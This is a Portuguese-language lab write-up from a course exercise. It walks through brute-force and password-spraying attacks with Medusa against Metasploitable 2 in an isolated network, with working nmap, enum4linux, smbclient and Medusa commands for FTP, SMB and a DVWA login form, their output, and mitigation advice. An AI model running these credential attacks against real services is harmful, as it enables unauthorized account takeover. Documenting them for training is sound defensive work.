# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático de simulação de ataques de força bruta em um ambiente controlado, utilizando **Kali Linux** como máquina atacante e **Metasploitable 2** como alvo vulnerável. O objetivo é compreender na prática como ataques de brute force e password spraying funcionam contra diferentes serviços (FTP, SMB e um formulário web - DVWA), e propor medidas de mitigação.

## 📖 Conteúdo do Curso Aplicado

Este projeto coloca em prática os conceitos abordados nas aulas:

- Principais Tipos de Ataques
- Password Spraying e Credential Stuffing
- Ambiente com Kali Linux e Metasploitable 2
- Alcançando a Máquina Vulnerável no Metasploitable 2
- Criando Arquivos de Usuários e Senhas Comuns
- Ataques de Força Bruta em Formulários de Login Web
- Criação de Wordlists
- Utilizando o Medusa para Simular Combinações de Acesso
- Ataque em Cadeia: Enumeração SMB e Password Spraying
- Simulando um Cenário Corporativo Mal Configurado
- Criando uma Lista de Usuários
- Testando o Acesso Utilizando Smbclient
- Aula Extra: Limitações do Medusa e Dicas Finais

## 🧪 Ambiente de Teste

- **Atacante:** Kali Linux
- **Alvo:** Metasploitable 2
- **Virtualização:** VirtualBox
- **Rede:** Host-only (ambiente isolado, sem acesso à internet)
- **Ferramenta principal:** Medusa
- **Ferramentas auxiliares:** `nmap`, `smbclient`, `enum4linux`

> ⚠️ Este teste foi realizado **exclusivamente em ambiente de laboratório isolado**, com máquinas de propósito didático (Metasploitable 2), sem qualquer impacto em sistemas de terceiros.

## 1. Reconhecimento do Alvo

Antes de qualquer tentativa de ataque, foi feito um escaneamento de portas e serviços com `nmap` para identificar os vetores de ataque disponíveis.

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

**Resultado:**

| Porta | Estado | Serviço     | Versão                                  |
|-------|--------|-------------|------------------------------------------|
| 21    | open   | ftp         | vsftpd 2.3.4                              |
| 22    | open   | ssh         | OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0) |
| 80    | open   | http        | Apache httpd 2.2.8 ((Ubuntu) DAV/2)       |
| 139   | open   | netbios-ssn | Samba smbd 3.X - 4.X (workgroup: WORKGROUP) |
| 445   | open   | netbios-ssn | Samba smbd 3.X - 4.X (workgroup: WORKGROUP) |


Com base nisso, foram definidos três cenários de ataque: **FTP**, **SMB** e **formulário web (DVWA)**.

## 2. Cenário 1 — Brute Force em FTP

### Wordlists utilizadas

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123455\npassword\nqwerty\nmsfadmin" > pass.txt
```

### Comando

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Observação:** na primeira execução o Medusa retornou o erro `ALERT: Host information must be supplied`, indicando um problema de sintaxe no comando (parâmetro `-h` não reconhecido corretamente). Isso reforça a importância de validar a sintaxe da ferramenta (`medusa -d` lista os módulos disponíveis, e `medusa` sem argumentos mostra o help completo).

## 3. Cenário 2 — Enumeração e Password Spraying em SMB

### Enumeração de shares com smbclient

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

**Shares encontrados:**

| Sharename | Tipo | Comentário                                    |
|-----------|------|-----------------------------------------------|
| print$    | Disk | Printer Drivers                               |
| tmp       | Disk | oh noes!                                      |
| opt       | Disk |                                                |
| IPC$      | IPC  | IPC Service (metasploitable server)           |
| ADMIN$    | IPC  | IPC Service (metasploitable server)           |
| msfadmin  | Disk | Home Directories                              |

Workgroup identificado: **METASPLOITABLE**

### Enumeração de usuários com enum4linux

```bash
enum4linux 192.168.56.101
```

A ferramenta listou diversos usuários e grupos de domínio do sistema (`bin`, `sys`, `sync`, `games`, `man`, `lp`, `mail`, `news`, `uucp`, `proxy`, `kmem`, `dialout`, `fax`, `voice`, `cdrom`, entre outros), confirmando a exposição de informações via NetBIOS/SMB sem autenticação forte.

### Password Spraying com Medusa

Wordlists:

```bash
echo -e "user\nmsfadmin\nadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Comando (password spraying: poucas senhas contra muitos usuários, reduzindo o risco de lockout):

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Resultado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

✅ Credencial válida encontrada: **msfadmin : msfadmin**, com acesso administrativo ao share `ADMIN$`.

> 💡 **Conceito:** esse ataque é um exemplo de **password spraying** (poucas senhas comuns testadas contra vários usuários), diferente de **credential stuffing**, que usa pares usuário:senha já vazados em outros serviços. O spraying é mais furtivo pois evita o lockout de conta ao não concentrar várias tentativas no mesmo usuário.

## 4. Cenário 3 — Brute Force em Formulário Web (DVWA)

### Comando

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```


**Resultado:** o Medusa retornou `[SUCCESS]` para todos os usuários testados (`user`, `msfadmin`, `admin`, `root`) com a senha `123455`.

> ⚠️ **Observação importante:** esse resultado é suspeito — não é comum *todas* as combinações retornarem sucesso. Isso provavelmente indica que a string definida em `FAIL=Login failed` não corresponde exatamente ao texto de erro real da página do DVWA, fazendo o Medusa interpretar erroneamente todas as tentativas como válidas (falso positivo). Esse é um ponto de aprendizado relevante: **a string de falha usada em módulos HTTP precisa ser validada manualmente antes de rodar o ataque**, inspecionando o HTML retornado em uma tentativa de login incorreta.
>
> Esse tipo de problema é exatamente o que foi abordado na aula **"Limitações do Medusa e Dicas Finais"**: o Medusa depende inteiramente da precisão da string de falha configurada, e um ajuste incorreto pode comprometer todo o resultado do teste — reforçando a necessidade de validação manual antes de confiar em ferramentas de automação de brute force.

## 5. Organização dos Arquivos

```bash
ls -l users.txt pass.txt
```

Wordlists geradas durante os testes, versionadas no diretório `wordlists/` deste repositório.

## 🛡️ Recomendações de Mitigação

- **Políticas de senha fortes:** mínimo de caracteres, complexidade e expiração periódica.
- **Bloqueio de conta (lockout):** após N tentativas falhas, bloquear temporariamente o usuário.
- **Rate limiting / fail2ban:** limitar tentativas de login por IP em serviços como FTP e SMB.
- **Desativar serviços desnecessários:** versões antigas como vsftpd 2.3.4 e Samba 3.X possuem vulnerabilidades conhecidas.
- **Autenticação multifator (MFA):** especialmente em serviços administrativos.
- **Monitoramento e alertas:** logs de autenticação devem ser monitorados para identificar padrões de brute force.
- **Validação cuidadosa de critérios de erro** em testes automatizados de formulários web, para evitar falsos positivos (como observado no Cenário 3).

## 📚 Aprendizados

- Diferença prática entre **brute force tradicional** (muitas senhas, poucos usuários) e **password spraying** (poucas senhas, muitos usuários), e por que o segundo é mais furtivo.
- Importância da enumeração prévia (nmap, smbclient, enum4linux) antes de qualquer tentativa de ataque.
- Necessidade de validar manualmente os parâmetros de módulos HTTP do Medusa antes de confiar nos resultados.
- Reforço de que testes desse tipo só devem ser feitos em ambientes controlados e autorizados.

---

**Disclaimer:** projeto desenvolvido exclusivamente para fins educacionais, em ambiente de laboratório isolado (VirtualBox, rede host-only), como parte do desafio da DIO.
